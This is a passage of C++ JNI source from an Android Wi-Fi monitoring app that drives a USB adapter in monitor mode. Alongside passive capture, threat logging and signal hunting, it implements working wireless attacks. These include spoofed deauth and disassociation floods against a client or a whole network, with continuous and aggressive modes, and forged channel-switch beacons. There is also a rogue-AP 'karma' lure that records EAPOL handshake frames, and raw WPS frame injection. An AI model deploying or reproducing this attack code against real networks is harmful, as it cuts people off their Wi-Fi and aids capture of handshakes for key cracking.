    if (std::sscanf(ourS.c_str(), "%x:%x:%x:%x:%x:%x", &v[0], &v[1], &v[2], &v[3], &v[4], &v[5]) != 6) return -1;
    for (int i = 0; i < 6; i++) our[i] = static_cast<uint8_t>(v[i]);
    if (channel != 0 && (channel < 1 || channel > 165)) return -1;
    {
        std::lock_guard<std::mutex> l(g_wps_mu);
        g_wps_ap = mac(ap);
        g_wps_our = mac(our);
        g_wps_buf.clear();
    }
    g_wps_channel = channel;
    return 0;
}

// 🪄 Disarm: clear the filter and the hold; the buffer is left for a final
// wpsEvents() read.
extern "C" JNIEXPORT void JNICALL
Java_com_whyfi_app_usbmon_UsbMonitorNative_wpsDisarm(JNIEnv *, jobject) {
    {
        std::lock_guard<std::mutex> l(g_wps_mu);
        g_wps_ap.clear();
        g_wps_our.clear();
    }
    g_wps_channel = 0;
}

// 🪄 Inject one raw 802.11 frame of the exchange (Kotlin builds it —
// association or EAPOL-EAP). Returns 1 sent, 0 no capture/TX, -1 radio
// refused. The radiotap preamble follows the current channel's band, the
// kick's rule.
extern "C" JNIEXPORT jint JNICALL
Java_com_whyfi_app_usbmon_UsbMonitorNative_wpsSend(JNIEnv *env, jobject, jbyteArray bytes) {
    if (!bytes) return 0;
    const jsize n = env->GetArrayLength(bytes);
    // The kick's lifetime handshake (review): the check and the send are
    // atomic with the capture's teardown, and the radiotap choice reads the
    // armed vectors under the same lock the kick loop uses.
    std::lock_guard<std::mutex> kl(g_kick_mu);
    if (!g_running.load() || !g_tx_armed.load() || !g_radio) return 0;
    const int hold = g_wps_channel.load();
    const int cur = static_cast<int>(g_stats[CURRENT_CHANNEL].load());
    // A held exchange airs only on its channel — a send racing the hop
    // thread's retune goes silent (the kick loop's gate; the Kotlin driver
    // retries).
    if (hold != 0 && cur != hold) return 0;
    std::vector<uint8_t> body(static_cast<size_t>(n));
    env->GetByteArrayRegion(bytes, 0, n, reinterpret_cast<jbyte *>(body.data()));
    const std::vector<uint8_t> &rt = (cur >= 1 && cur <= 14) ? g_rt_24 : g_rt_5;
    std::vector<uint8_t> pkt;
    pkt.reserve(rt.size() + body.size());
    pkt.insert(pkt.end(), rt.begin(), rt.end());
    pkt.insert(pkt.end(), body.begin(), body.end());
    return g_radio->send_packet(pkt.data(), pkt.size()) ? 1 : -1;
}

// 🧲 Inject one raw 802.11 frame of the lure AND record it — TX does not
// loop back over the air (the lykers kick bench: 456 sent, 0 attributable
// received; a half-duplex radio cannot RX while it TXes), so without this
// our M1 half of the pair would exist nowhere: not in the PCAP, not in the
// 🔑 evidence. Returns 1 sent-and-recorded, 0 no capture/TX/channel gate
// (the wpsSend hold rule — the Kotlin driver retries), -1 radio refused.
extern "C" JNIEXPORT jint JNICALL
Java_com_whyfi_app_usbmon_UsbMonitorNative_karmaSend(JNIEnv *env, jobject, jbyteArray bytes) {
    if (!bytes) return 0;
    const jsize n = env->GetArrayLength(bytes);
    std::lock_guard<std::mutex> kl(g_kick_mu);  // the kick lifetime handshake
    if (!g_running.load() || !g_tx_armed.load() || !g_radio) return 0;
    if (!g_karma_armed.load()) return 0;
    const int hold = g_karma_channel.load();
    const int cur = static_cast<int>(g_stats[CURRENT_CHANNEL].load());
    if (hold != 0 && cur != hold) return 0;
    std::vector<uint8_t> body(static_cast<size_t>(n));
    env->GetByteArrayRegion(bytes, 0, n, reinterpret_cast<jbyte *>(body.data()));
    const std::vector<uint8_t> &rt = (cur >= 1 && cur <= 14) ? g_rt_24 : g_rt_5;
    std::vector<uint8_t> pkt;
    pkt.reserve(rt.size() + body.size());
    pkt.insert(pkt.end(), rt.begin(), rt.end());
    pkt.insert(pkt.end(), body.begin(), body.end());
    if (!g_radio->send_packet(pkt.data(), pkt.size())) return -1;
    // Sent. Record exactly what the air would have shown us: the 802.11
    // frame with an FCS (zero — nothing verifies it downstream; LuckyShot
    // strips 4, the classifier never checks), into the PCAP and through the
    // same EAPOL pair-mask update the RX path uses.
    std::vector<uint8_t> recorded = body;
    recorded.insert(recorded.end(), {0, 0, 0, 0});
    {
        Packet p;
        p.Data = std::span<uint8_t>(recorded);
        writePcap(p);
    }
    {
        // Same order as the kick thread (kick_mu -> sets_mu): no inversion.
        std::lock_guard<std::mutex> sl(g_sets_mu);
        noteEapol(recorded.data(), recorded.size());
    }
    return 1;
}

// 🪄 Frames since the last call: "type<TAB>hex" lines (auth/assoc/eapol).
extern "C" JNIEXPORT jstring JNICALL
Java_com_whyfi_app_usbmon_UsbMonitorNative_wpsEvents(JNIEnv *env, jobject) {
    std::string out;
    {
        std::lock_guard<std::mutex> l(g_wps_mu);
        for (const auto &line : g_wps_buf) { out += line; out += '\n'; }
        g_wps_buf.clear();
    }
    return newStringUtf8Bytes(env, out);
}

// 🧲 Karma arm: the rogue AP for the (any) client. Wildcard peer — unlike
// wpsArm's fixed (ap, our) pair. Holds [channel] like the kick/wps arms.
// Returns 0 armed, -1 no capture / TX not armed / kick or wps active /
// bad MAC / bad channel.
extern "C" JNIEXPORT jint JNICALL
Java_com_whyfi_app_usbmon_UsbMonitorNative_karmaArm(JNIEnv *env, jobject, jstring ourStr,
                                                    jint channel) {
    if (!g_running.load() || !g_tx_armed.load()) return -1;
    const std::string ourS = jstr(env, ourStr);
    std::lock_guard<std::mutex> arm(g_arm_mu);  // check + set are one step
    // One active radio op ever: a running kick owns the radio, and a WPS
    // exchange is the enrollee role — karma is the AP role.
    if (g_kick_channel.load() > 0 || g_kick_active.load()) return -1;
    if (wpsArmed()) return -1;
    unsigned v[6];
    if (std::sscanf(ourS.c_str(), "%x:%x:%x:%x:%x:%x", &v[0], &v[1], &v[2], &v[3], &v[4], &v[5]) != 6) return -1;
    if (channel != 0 && (channel < 1 || channel > 165)) return -1;
    {
        std::lock_guard<std::mutex> l(g_karma_mu);
        for (int i = 0; i < 6; i++) g_karma_our_b[i] = static_cast<uint8_t>(v[i]);
        g_karma_buf.clear();
    }
    g_karma_channel = channel;
    g_karma_armed = true;
    return 0;
}

// 🧲 Disarm: stop draining and release the hold; the buffer is left for a
// final karmaEvents() read, like wpsDisarm.
extern "C" JNIEXPORT void JNICALL
Java_com_whyfi_app_usbmon_UsbMonitorNative_karmaDisarm(JNIEnv *, jobject) {
    g_karma_armed = false;
    g_karma_channel = 0;
}

// 🧲 Frames since the last call: "kind<TAB>hex" lines
// (probe|auth|assoc|eapol — KarmaDrain.h's gate decides).
extern "C" JNIEXPORT jstring JNICALL
Java_com_whyfi_app_usbmon_UsbMonitorNative_karmaEvents(JNIEnv *env, jobject) {
    std::string out;
    {
        std::lock_guard<std::mutex> l(g_karma_mu);
        for (const auto &line : g_karma_buf) { out += line; out += '\n'; }
        g_karma_buf.clear();
    }
    return newStringUtf8Bytes(env, out);
}

// Threat events since the last call, one line per deauth/disassoc frame
// (MonitorThreats.parse — keep in sync):
// bootMs, kind (deauth/disassoc), sender, target, reason, channel, rssi
extern "C" JNIEXPORT jstring JNICALL
Java_com_whyfi_app_usbmon_UsbMonitorNative_threatEvents(JNIEnv *env, jobject) {
    std::string out;
    {
        std::lock_guard<std::mutex> tl(g_threat_mu);
        for (const auto &line : g_threat_buf) { out += line; out += '\n'; }
        g_threat_buf.clear();
    }
    return newStringUtf8Bytes(env, out);
}

// ⚡ Armed kick: [count] spoofed deauth (or disassoc) frames "from" apMac,
// to clientMac or the whole BSS when empty. Reason 7 ("class 3 frame from
// a nonassociated station") like the common attack tools; NOACK radiotap —
// this radio is not addr2, so nobody ACKs it anyway. 1M CCK on 2.4 GHz for
// the link budget, 6M OFDM elsewhere. Returns frames sent, or -1 when no
// capture is running / TX never armed.
extern "C" JNIEXPORT jint JNICALL
Java_com_whyfi_app_usbmon_UsbMonitorNative_kick(JNIEnv *env, jobject, jstring apStr, jstring clientStr,
                                                jint count, jboolean disassoc) {
    const std::string apS = jstr(env, apStr), clS = jstr(env, clientStr);
    if (!g_running.load() || count <= 0) return -1;
    // One active radio op: an armed WPS exchange or a karma lure owns the
    // radio (security review: the same gate kickStart got).
    if (wpsArmed() || karmaArmed()) return -1;
    uint8_t ap[6], client[6];
    unsigned v[6];
    // Six octets, six specifiers: the five-%x form always returned 5 != 6 and
    // refused every kick at MAC parsing (bench round 2026-12-22 — the two
    // -Wformat-extra-args warnings on this line were this bug).
    if (apS.size() < 17 || std::sscanf(apS.c_str(), "%x:%x:%x:%x:%x:%x", &v[0], &v[1], &v[2], &v[3], &v[4], &v[5]) != 6)
        return -1;
    for (int i = 0; i < 6; i++) ap[i] = static_cast<uint8_t>(v[i]);
    if (clS.size() >= 17 && std::sscanf(clS.c_str(), "%x:%x:%x:%x:%x:%x", &v[0], &v[1], &v[2], &v[3], &v[4], &v[5]) == 6)
        for (int i = 0; i < 6; i++) client[i] = static_cast<uint8_t>(v[i]);
    else
        for (int i = 0; i < 6; i++) client[i] = 0xff;  // whole BSS
    const int ch = static_cast<int>(g_stats[CURRENT_CHANNEL].load());
    int sent = 0;
    // Lifetime handshake: the armed flag, the radio pointer and the whole
    // send loop sit under g_kick_mu, and runProbe's teardown holds the same
    // mutex across StopRxLoop/join/reset — a kick can never be in flight
    // when the radio dies (security review: use-after-free race).
    {
        std::lock_guard<std::mutex> kl(g_kick_mu);
        if (!g_tx_armed.load() || !g_radio) return -1;
        const std::vector<uint8_t> &rt = (ch >= 1 && ch <= 14) ? g_rt_24 : g_rt_5;
        for (int i = 0; i < count && !g_stop.load(); i++) {
            std::vector<uint8_t> f = devourer::sta::mgmt_hdr(
                disassoc == JNI_TRUE ? devourer::sta::kFcDisassoc : devourer::sta::kFcDeauth,
                client, ap, ap);
            devourer::sta::put_le16(f, 7);
            devourer::sta::assign_seq(f, g_kick_seq++);
            std::vector<uint8_t> pkt;
            pkt.reserve(rt.size() + f.size());
            pkt.insert(pkt.end(), rt.begin(), rt.end());
            pkt.insert(pkt.end(), f.begin(), f.end());
            if (!g_radio->send_packet(pkt.data(), pkt.size())) break;
            sent++;
        }
    }
    g_stats[KICK_FRAMES] += sent;
    if (sent > 0)
        trace("kick: " + std::to_string(sent) + " " + (disassoc == JNI_TRUE ? "disassoc" : "deauth") +
              " from " + apS + " to " + (clS.empty() ? "the whole BSS" : clS) + " on channel " + std::to_string(ch));
    return sent;
}

// ⚡ Continuous kick: deauth bursts and/or a CSA beacon train every tick
// (250 ms continuous, 100 ms aggressive; one tick for a one-shot) "from"
// apMac to clientMac (empty = the whole BSS), until kickStop(), a
// new kickStart, or the capture ends. mode is MonitorKickMode.native
// (0 deauth, 1 CSA, 2 both; anything else falls back to deauth, the same
// stale-pairing guard as the Kotlin side's fromNative); intensity is
// MonitorKickIntensity.native (0 one-shot, 1 continuous, 2 aggressive;
// anything else falls back to continuous, the Kotlin side's fromNative).
// Returns the channel
// the hop loop holds for the kick (the AP's announced channel, ≥ 1), 0
// when it runs unheld (unknown or not holdable channel, deauth only), or
// negative on refusal: -1 no capture / TX never armed / a bad MAC, -2 CSA
// mode with no usable announced channel or an SSID past the 32-octet
// 802.11 limit.
extern "C" JNIEXPORT jint JNICALL
Java_com_whyfi_app_usbmon_UsbMonitorNative_kickStart(JNIEnv *env, jobject, jstring apStr, jstring clientStr,
                                                     jint mode, jint intensity) {
    const std::string apS = jstr(env, apStr), clS = jstr(env, clientStr);
    if (!g_running.load() || !g_tx_armed.load()) return -1;
    // One active radio op (review): an armed WPS exchange or a karma
    // lure owns the radio (security review: the gate the other arms got).
    if (wpsArmed() || karmaArmed()) return -1;
    uint8_t ap[6], client[6];
    unsigned v[6];
    // The six-specifier form, like setHunt: one %x per MAC octet, so the
    // == 6 check can actually pass (a dropped specifier always fails it).
    if (apS.size() < 17 || std::sscanf(apS.c_str(), "%x:%x:%x:%x:%x:%x", &v[0], &v[1], &v[2], &v[3], &v[4], &v[5]) != 6)
        return -1;
    for (int i = 0; i < 6; i++) ap[i] = static_cast<uint8_t>(v[i]);
    if (clS.size() >= 17 && std::sscanf(clS.c_str(), "%x:%x:%x:%x:%x:%x", &v[0], &v[1], &v[2], &v[3], &v[4], &v[5]) == 6)
        for (int i = 0; i < 6; i++) client[i] = static_cast<uint8_t>(v[i]);
    else
        for (int i = 0; i < 6; i++) client[i] = 0xff;  // whole BSS
    if (mode != 0 && mode != 1 && mode != 2) mode = 0;
    if (intensity != 0 && intensity != 1 && intensity != 2) intensity = 1;
    // The AP's facts for the hold and the beacon body — copied out under the
    // map's lock; never read under g_sets_mu while sending.
    int annCh = 0, newCh = 0;
    std::string ssid;
    {
        std::lock_guard<std::mutex> lock(g_sets_mu);
        auto it = g_devices.find(key(ap));
        if (it != g_devices.end()) { annCh = it->second.annCh; ssid = it->second.ssid; }
    }
    // CSA gate (the ruling): refuse when the AP's channel is unknown or has
    // no valid adjacent channel — buildCsaBeacon does not range-gate its
    // inputs, this is the gate — or when its SSID is past the 32-octet
    // 802.11 limit (append_ssid's refusal): buildCsaBeacon would return an
    // empty vector every tick and the loop would be a silent no-op. Refused
    // before stopping a running kick, so a refused start leaves the old one
    // alive.
    if (mode != 0) {
        if (annCh == 0) return -2;
        newCh = whyfi::csaAdjacentChannel(annCh);
        if (newCh == 0) return -2;
        if (ssid.size() > 32) return -2;
    }
    // Channel hold validity (a validity gate, not a mode gate): only hold a
    // channel the picker regards as a real one. annCh comes from a beacon's
    // IE and could name something outside every modelled band group, which
    // FastRetune would then hold onto; for CSA modes newCh != 0 already
    // proved it valid. Invalid or unknown → run unheld, exactly the
    // unknown-channel path (the user decision: deauth still runs, the
    // radio keeps hopping).
    const int hold = (annCh != 0 && (newCh != 0 || whyfi::csaAdjacentChannel(annCh) != 0)) ? annCh : 0;
    // One active kick: stop any running loop (the same procedure as
    // kickStop) and start ours under one hold of the lifecycle mutex, so a
    // concurrent stop cannot land between the two.
    {
        std::lock_guard<std::mutex> tl(g_kick_thread_mu);
        // A replaced kick's total survives only here (see the global above):
        // captured before the counter restarts, read once by kickReplaced.
        if (stopKickLoopLocked())
            g_kick_replaced_frames = g_kick_loop_frames.load();
        g_kick_loop_frames = 0;  // fresh count, like kickStop's exchange
        g_kick_channel = hold;
        g_kick_active = true;
        // The lambda copies the MAC arrays (a std::thread ctor would decay
        // them to pointers into this frame).
        g_kick_thread = std::thread([ap, client, mode, annCh, newCh, ssid, intensity] {
            kickLoop(ap, client, mode, annCh, newCh, ssid, intensity);
        });
    }
    trace("kick: " + std::string(intensity == 0 ? "one-shot" : intensity == 2 ? "aggressive" : "continuous") +
          " " + std::string(mode == 1 ? "CSA" : mode == 2 ? "both" : "deauth") +
          " from " + apS + " to " + (clS.empty() ? "the whole BSS" : clS) +
          (hold > 0 ? " on channel " + std::to_string(hold)
                    : annCh != 0 ? " (channel " + std::to_string(annCh) + " not holdable, hopping)"
                                 : " (channel unknown, hopping)"));
    return hold;
}

// ⚡ Stop the running continuous kick (if any) and return the frames it
// sent — the loop's own count in addition to the KICK_FRAMES stat, also
// when called after the capture ended (only this exchange zeroes it); 0
// when none was running.
extern "C" JNIEXPORT jint JNICALL
Java_com_whyfi_app_usbmon_UsbMonitorNative_kickStop(JNIEnv *, jobject) {
    bool wasActive;
    int frames;
    {
        std::lock_guard<std::mutex> tl(g_kick_thread_mu);
        wasActive = stopKickLoopLocked();
        frames = g_kick_loop_frames.exchange(0);
    }
    if (wasActive) trace("kick: stopped after " + std::to_string(frames) + " frames");
    return frames;
}

// ⚡ Frames the kick a new kickStart replaced had sent (see the global
// above): consumed once by the service after a successful start, for the
// replaced kick's kick_stop event — 0 = nothing was replaced.
extern "C" JNIEXPORT jint JNICALL
Java_com_whyfi_app_usbmon_UsbMonitorNative_kickReplaced(JNIEnv *, jobject) {
    return g_kick_replaced_frames.exchange(0);
}

// Hunt target as "aa:bb:cc:dd:ee:ff" (empty ends the hunt) and the channel
// to stay on (0 = keep hopping). Clears the reading buffer.
extern "C" JNIEXPORT void JNICALL
Java_com_whyfi_app_usbmon_UsbMonitorNative_setHunt(JNIEnv *env, jobject, jstring macStr, jint channel) {
    const std::string m = jstr(env, macStr);
    uint8_t b[6] = {0};
    unsigned v[6];
    unsigned long long k = 0;
    if (m.size() >= 17 && std::sscanf(m.c_str(), "%x:%x:%x:%x:%x:%x", &v[0], &v[1], &v[2], &v[3], &v[4], &v[5]) == 6) {
        for (int i = 0; i < 6; i++) b[i] = static_cast<uint8_t>(v[i]);
        k = key(b);
    }
    {
        std::lock_guard<std::mutex> hl(g_hunt_mu);
        g_hunt_buf.clear();
    }
    if (k != g_hunt_key.load()) { g_stats[HUNT_FRAMES] = 0; g_stats[HUNT_WITH_RSSI] = 0; g_hunt_beacon_channel = 0; }
    g_hunt_key = k;
    // A lock goes to the AP's beacon channel when known (see above).
    const int beaconCh = g_hunt_beacon_channel.load();
    if (k != 0 && channel > 0 && beaconCh > 0) channel = beaconCh;
    g_hunt_channel = k != 0 && channel > 0 && channel < 256 ? channel : 0;
    if (g_running) trace(k != 0 ? "hunt: target " + m + (channel > 0 ? " on channel " + std::to_string(channel) : " (hopping)")
                                : "hunt ended: hopping again");
}

// RX chains of the running adapter, -1 while none runs.
extern "C" JNIEXPORT jint JNICALL
Java_com_whyfi_app_usbmon_UsbMonitorNative_rxChains(JNIEnv *, jobject) { return g_rx_chains.load(); }

// Aim: per-antenna readings (directional + omni antenna pair) on or off.
extern "C" JNIEXPORT void JNICALL
Java_com_whyfi_app_usbmon_UsbMonitorNative_setHuntSplit(JNIEnv *, jobject, jboolean on) {
    if (g_hunt_split.exchange(on == JNI_TRUE) != (on == JNI_TRUE) && g_running)
        trace(on ? "aim: per-antenna readings on" : "aim: per-antenna readings off");
}

// Readings since the last call, flat [bootMs, rssi, chainA, chainB, channel, ...]
// (-1000 = that path had no signal).
extern "C" JNIEXPORT jlongArray JNICALL
Java_com_whyfi_app_usbmon_UsbMonitorNative_huntReadings(JNIEnv *env, jobject) {
    std::vector<jlong> flat;
    {
        std::lock_guard<std::mutex> hl(g_hunt_mu);
        flat.assign(g_hunt_buf.begin(), g_hunt_buf.end());
        g_hunt_buf.clear();
    }
    jlongArray arr = env->NewLongArray(static_cast<jsize>(flat.size()));
    env->SetLongArrayRegion(arr, 0, static_cast<jsize>(flat.size()), flat.data());
    return arr;
}

// Hunt diagnostics since the last call, then reset: [cck, ofdm, minCck,
// maxCck, minGain, maxGain, reserved PWDB range, lastRate, reserved AGC,
// raw path A, reserved PWDB, pathA, minA, maxA, pathB, minB, maxB, switches, split on, path
// now, rx chains, path switchable] (dBm; max -1000 = none).
extern "C" JNIEXPORT jlongArray JNICALL
Java_com_whyfi_app_usbmon_UsbMonitorNative_huntDiag(JNIEnv *env, jobject) {
    HuntDiag d;
    {
        std::lock_guard<std::mutex> hl(g_hunt_mu);
        d = g_hunt_diag;
        g_hunt_diag = HuntDiag{};
    }
    jlong out[23] = {d.cck, d.ofdm, d.minCck, d.maxCck, d.minGain, d.maxGain, d.minPwdb, d.maxPwdb,
                     d.lastRate, d.lastAgc, d.lastGainA, d.lastPwdb,
                     d.pathA, d.minA, d.maxA, d.pathB, d.minB, d.maxB, d.switches,
                     g_hunt_split.load() ? 1 : 0, g_hunt_path.load(), g_rx_chains.load(), g_path_switchable.load() ? 1 : 0};
    jlongArray arr = env->NewLongArray(23);
    env->SetLongArrayRegion(arr, 0, 23, out);
    return arr;
}
